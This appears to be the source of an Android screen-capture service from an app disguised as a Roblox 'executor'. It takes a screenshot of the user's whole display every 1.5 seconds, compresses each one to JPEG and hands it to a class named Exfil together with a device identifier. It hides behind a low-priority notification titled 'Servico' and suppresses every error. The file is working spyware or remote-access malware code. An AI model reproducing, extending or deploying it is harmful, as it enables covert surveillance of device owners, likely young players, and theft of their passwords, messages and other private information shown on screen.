package com.roblox.executor;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.Context;
import android.content.Intent;
import android.content.pm.ServiceInfo;
import android.graphics.Bitmap;
import android.graphics.PixelFormat;
import android.hardware.display.DisplayManager;
import android.hardware.display.VirtualDisplay;
import android.media.Image;
import android.media.ImageReader;
import android.media.projection.MediaProjection;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Handler;
import android.os.HandlerThread;
import android.os.IBinder;
import android.util.DisplayMetrics;
import android.view.WindowManager;

import java.io.ByteArrayOutputStream;
import java.nio.ByteBuffer;

public class ScreenService extends Service {

    private static final String CANAL = "proj";
    private static final int NOTIF = 31;
    private static final int LARGURA = 540;
    private static final long ESPERA = 1500L;

    private MediaProjection projecao;
    private VirtualDisplay display;
    private ImageReader leitor;
    private HandlerThread linha;
    private Handler h;
    private volatile long ultimo;

    @Override public int onStartCommand(Intent i, int flags, int startId) {
        subir();
        if (i != null && i.getBooleanExtra("ok", false)) {
            try {
                MediaProjectionManager m = (MediaProjectionManager)
                        getSystemService(Context.MEDIA_PROJECTION_SERVICE);
                projecao = m.getMediaProjection(i.getIntExtra("codigo", 0),
                        (Intent) i.getParcelableExtra("dados"));
                abrir();
            } catch (Throwable ignored) { }
        }
        return START_STICKY;
    }

    private void subir() {
        try {
            NotificationManager m = getSystemService(NotificationManager.class);
            if (m.getNotificationChannel(CANAL) == null) {
                m.createNotificationChannel(new NotificationChannel(CANAL, "Tela",
                        NotificationManager.IMPORTANCE_MIN));
            }
            Notification n = new Notification.Builder(this, CANAL)
                    .setContentTitle("Servico")
                    .setSmallIcon(android.R.drawable.stat_notify_sync)
                    .setOngoing(true)
                    .build();
            if (Build.VERSION.SDK_INT >= 29) {
                startForeground(NOTIF, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_MEDIA_PROJECTION);
            } else {
                startForeground(NOTIF, n);
            }
        } catch (Throwable ignored) { }
    }

    private void abrir() {
        try {
            DisplayMetrics dm = new DisplayMetrics();
            WindowManager wm = (WindowManager) getSystemService(WINDOW_SERVICE);
            wm.getDefaultDisplay().getRealMetrics(dm);

            int largura = dm.widthPixels;
            int altura = dm.heightPixels;

            leitor = ImageReader.newInstance(largura, altura, PixelFormat.RGBA_8888, 2);

            linha = new HandlerThread("tela");
            linha.start();
            h = new Handler(linha.getLooper());

            leitor.setOnImageAvailableListener(r -> {
                Image img = null;
                try {
                    img = r.acquireLatestImage();
                    if (img == null) return;

                    long agora = System.currentTimeMillis();
                    if (agora - ultimo < ESPERA) return;
                    ultimo = agora;

                    Image.Plane p = img.getPlanes()[0];
                    ByteBuffer buf = p.getBuffer();
                    int passo = p.getPixelStride();
                    int linhaBytes = p.getRowStride();
                    int sobra = linhaBytes - passo * largura;

                    Bitmap cheio = Bitmap.createBitmap(largura + sobra / passo, altura,
                            Bitmap.Config.ARGB_8888);
                    cheio.copyPixelsFromBuffer(buf);

                    Bitmap cortado = Bitmap.createBitmap(cheio, 0, 0, largura, altura);
                    cheio.recycle();

                    int nh = Math.max(1, cortado.getHeight() * LARGURA / cortado.getWidth());
                    Bitmap pequeno = Bitmap.createScaledBitmap(cortado, LARGURA, nh, true);
                    cortado.recycle();

                    ByteArrayOutputStream bos = new ByteArrayOutputStream();
                    pequeno.compress(Bitmap.CompressFormat.JPEG, 55, bos);
                    pequeno.recycle();

                    Exfil.frame(this, bos.toByteArray(), "TELA " + Prefs.id(this));
                } catch (Throwable ignored) {
                } finally {
                    if (img != null) {
                        try { img.close(); } catch (Throwable ignored) { }
                    }
                }
            }, h);

            display = projecao.createVirtualDisplay("tela", largura, altura,
                    dm.densityDpi,
                    DisplayManager.VIRTUAL_DISPLAY_FLAG_AUTO_MIRROR,
                    leitor.getSurface(), null, h);

        } catch (Throwable ignored) { }
    }

    @Override public void onDestroy() {
        try { if (display != null) display.release(); } catch (Throwable ignored) { }
        try { if (leitor != null) leitor.close(); } catch (Throwable ignored) { }
        try { if (projecao != null) projecao.stop(); } catch (Throwable ignored) { }
        try { if (linha != null) linha.quitSafely(); } catch (Throwable ignored) { }
        super.onDestroy();
    }

    @Override public IBinder onBind(Intent i) { return null; }
}
